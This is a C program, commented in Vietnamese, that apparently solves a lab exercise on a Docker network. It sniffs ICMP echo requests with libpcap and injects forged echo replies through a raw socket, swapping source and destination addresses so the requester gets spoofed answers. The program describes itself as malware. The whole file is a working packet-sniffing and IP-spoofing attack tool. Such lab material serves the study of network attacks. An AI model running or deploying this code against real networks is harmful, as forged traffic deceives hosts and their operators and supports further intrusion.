#include <pcap.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <netinet/ip.h>
#include <netinet/ip_icmp.h>
#include <arpa/inet.h>
#include <unistd.h>

/* Cấu trúc ICMP Header chuẩn */
struct icmpheader {
    unsigned char  type;        // Loại thông điệp (8: Request, 0: Reply)
    unsigned char  code;        // Mã phụ (mặc định là 0)
    unsigned short checksum;    // Mã kiểm tra lỗi cho ICMP
    unsigned short id;          // Định danh gói tin (để khớp Request/Reply)
    unsigned short seq;         // Số thứ tự gói tin
};

/* Hàm tính toán Checksum bắt buộc cho ICMP */
unsigned short in_cksum(unsigned short *addr, int len) {
    int nleft = len;
    int sum = 0;
    unsigned short *w = addr;
    unsigned short answer = 0;

    while (nleft > 1) {
        sum += *w++;
        nleft -= 2;
    }
    if (nleft == 1) {
        *(unsigned char *)(&answer) = *(unsigned char *)w;
        sum += answer;
    }
    sum = (sum >> 16) + (sum & 0xffff);
    sum += (sum >> 16);
    answer = ~sum;
    return answer;
}

/* Hàm sử dụng Raw Socket để bắn gói tin IP/ICMP giả mạo ra mạng */
void send_raw_ip_packet(struct iphdr* st_ip, struct icmpheader* st_icmp, u_char* payload, int payload_len) {
    // 1. Tạo một Raw Socket với quyền kiểm soát IP Header (IPPROTO_RAW)
    int sock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
    if (sock < 0) {
        perror("Lỗi tạo Raw Socket");
        return;
    }

    // 2. Bật tùy chọn cho phép tự điền cấu trúc IP Header
    int one = 1;
    setsockopt(sock, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one));

    // 3. Cấu hình địa chỉ đích cho hàm socket hệ thống
    struct sockaddr_in sin;
    sin.sin_family = AF_INET;
    sin.sin_addr.s_addr = st_ip->daddr;

    // 4. Khởi tạo bộ đệm chứa toàn bộ gói tin thô (IP + ICMP + Payload)
    char buffer[1500];
    memset(buffer, 0, 1500);

    // Sao chép tuần tự các lớp Header và dữ liệu vào bộ đệm
    memcpy(buffer, st_ip, sizeof(struct iphdr));
    memcpy(buffer + sizeof(struct iphdr), st_icmp, sizeof(struct icmpheader));
    if (payload_len > 0) {
        memcpy(buffer + sizeof(struct iphdr) + sizeof(struct icmpheader), payload, payload_len);
    }

    // 5. Phát gói tin giả mạo ra mạng mạng LAN
    sendto(sock, buffer, ntohs(st_ip->tot_len), 0, (struct sockaddr *)&sin, sizeof(sin));
    close(sock);
}

/* Hàm callback được pcap tự động gọi mỗi khi bắt được một gói tin */
void got_packet(u_char *args, const struct pcap_pkthdr *header, const u_char *packet) {
    // Trích xuất IP Header từ gói tin bắt được (Bỏ qua 14 bytes Ethernet Header)
    struct iphdr *ip = (struct iphdr *)(packet + 14);
    
    // Tính toán độ dài chính xác của IP Header để định vị tầng tiếp theo
    int ip_header_len = ip->ihl * 4;
    
    // Định vị cấu trúc ICMP Header nằm ngay sau IP Header
    struct icmpheader *icmp = (struct icmpheader *)(packet + 14 + ip_header_len);

    // KIỂM TRA: Chỉ xử lý nếu gói tin là ICMP Echo Request (type == 8)
    if (ip->protocol == IPPROTO_ICMP && icmp->type == 8) {
        struct in_addr src_addr, dst_addr;
        src_addr.s_addr = ip->saddr;
        dst_addr.s_addr = ip->daddr;
        
        printf("[!] Phát hiện Ping Request: %s -> %s\n", inet_ntoa(src_addr), inet_ntoa(dst_addr));

        // Xác định độ dài của vùng dữ liệu đi kèm (Payload) nếu có
        int icmp_header_len = sizeof(struct icmpheader);
        int payload_offset = 14 + ip_header_len + icmp_header_len;
        int payload_len = ntohs(ip->tot_len) - (ip_header_len + icmp_header_len);
        u_char *payload = (u_char *)(packet + payload_offset);

        // TIẾN HÀNH GIẢ MẠO GÓI TIN PHẢN HỒI (ICMP Echo Reply)
        struct iphdr spoof_ip;
        struct icmpheader spoof_icmp;

        // Cấu hình IP Header mới: ĐẢO NGƯỢC địa chỉ Nguồn và Đích của gói tin gốc
        spoof_ip.version = 4;
        spoof_ip.ihl = 5;
        spoof_ip.tos = 0;
        spoof_ip.id = ip->id;
        spoof_ip.frag_off = 0;
        spoof_ip.ttl = 64;
        spoof_ip.protocol = IPPROTO_ICMP;
        spoof_ip.saddr = ip->daddr; // Đích cũ biến thành Nguồn giả mạo mới
        spoof_ip.daddr = ip->saddr; // Nguồn cũ biến thành Đích nhận mới
        spoof_ip.tot_len = htons(sizeof(struct iphdr) + sizeof(struct icmpheader) + payload_len);
        spoof_ip.check = 0;         // Để Kernel tự động tính toán Checksum cho IP Header

        // Cấu hình ICMP Header mới: Chuyển thành loại Echo Reply (type == 0)
        spoof_icmp.type = 0; 
        spoof_icmp.code = 0;
        spoof_icmp.id = icmp->id;   // Giữ nguyên ID gốc để hệ thống máy nạn nhân khớp lệnh
        spoof_icmp.seq = icmp->seq; // Giữ nguyên số thứ tự gói tin gốc
        spoof_icmp.checksum = 0;

        // Cần tính toán lại checksum cho toàn bộ phân đoạn ICMP mới (gồm cả dữ liệu đính kèm)
        char icmp_buf[1500];
        memset(icmp_buf, 0, 1500);
        memcpy(icmp_buf, &spoof_icmp, sizeof(struct icmpheader));
        if (payload_len > 0) {
            memcpy(icmp_buf + sizeof(struct icmpheader), payload, payload_len);
        }
        spoof_icmp.checksum = in_cksum((unsigned short *)icmp_buf, sizeof(struct icmpheader) + payload_len);

        // Gửi gói tin giả mạo đi
        send_raw_ip_packet(&spoof_ip, &spoof_icmp, payload, payload_len);
        printf("    --> Đã tiêm gói tin Echo Reply giả mạo quay lại cho %s!\n\n", inet_ntoa(src_addr));
    }
}

int main() {
    pcap_t *handle;
    char errbuf[PCAP_ERRBUF_SIZE];
    struct bpf_program fp;
    char filter_exp[] = "icmp and icmp[icmptype] = 8"; // Bộ lọc BPF: Chỉ bắt gói tin ICMP Echo Request
    bpf_u_int32 net = 0;

    // LƯU Ý: Đổi "br-684777857ad7" thành tên card mạng chính xác bạn nhìn thấy trong Wireshark của bạn
    char *interface_name = "br-684777857ad7";

    // Mở phiên pcap để lắng nghe trực tiếp trên mạng LAN của Docker
    handle = pcap_open_live(interface_name, BUFSIZ, 1, 1000, errbuf);
    if (handle == NULL) {
        fprintf(stderr, "Không thể mở thiết bị mạng %s\n", interface_name);
        return 1;
    }

    // Biên dịch và thiết lập bộ lọc mạng
    if (pcap_compile(handle, &fp, filter_exp, 0, net) < 0 || pcap_setfilter(handle, &fp) < 0) {
        fprintf(stderr, "Lỗi thiết lập bộ lọc BPF\n");
        return 1;
    }

    printf("[+] Mã độc C Sniff-and-Spoof đang chạy trên giao diện %s...\n", interface_name);
    
    // Bắt đầu vòng lặp nghe lén vô hạn
    pcap_loop(handle, -1, got_packet, NULL);

    pcap_close(handle);
    return 0;
}
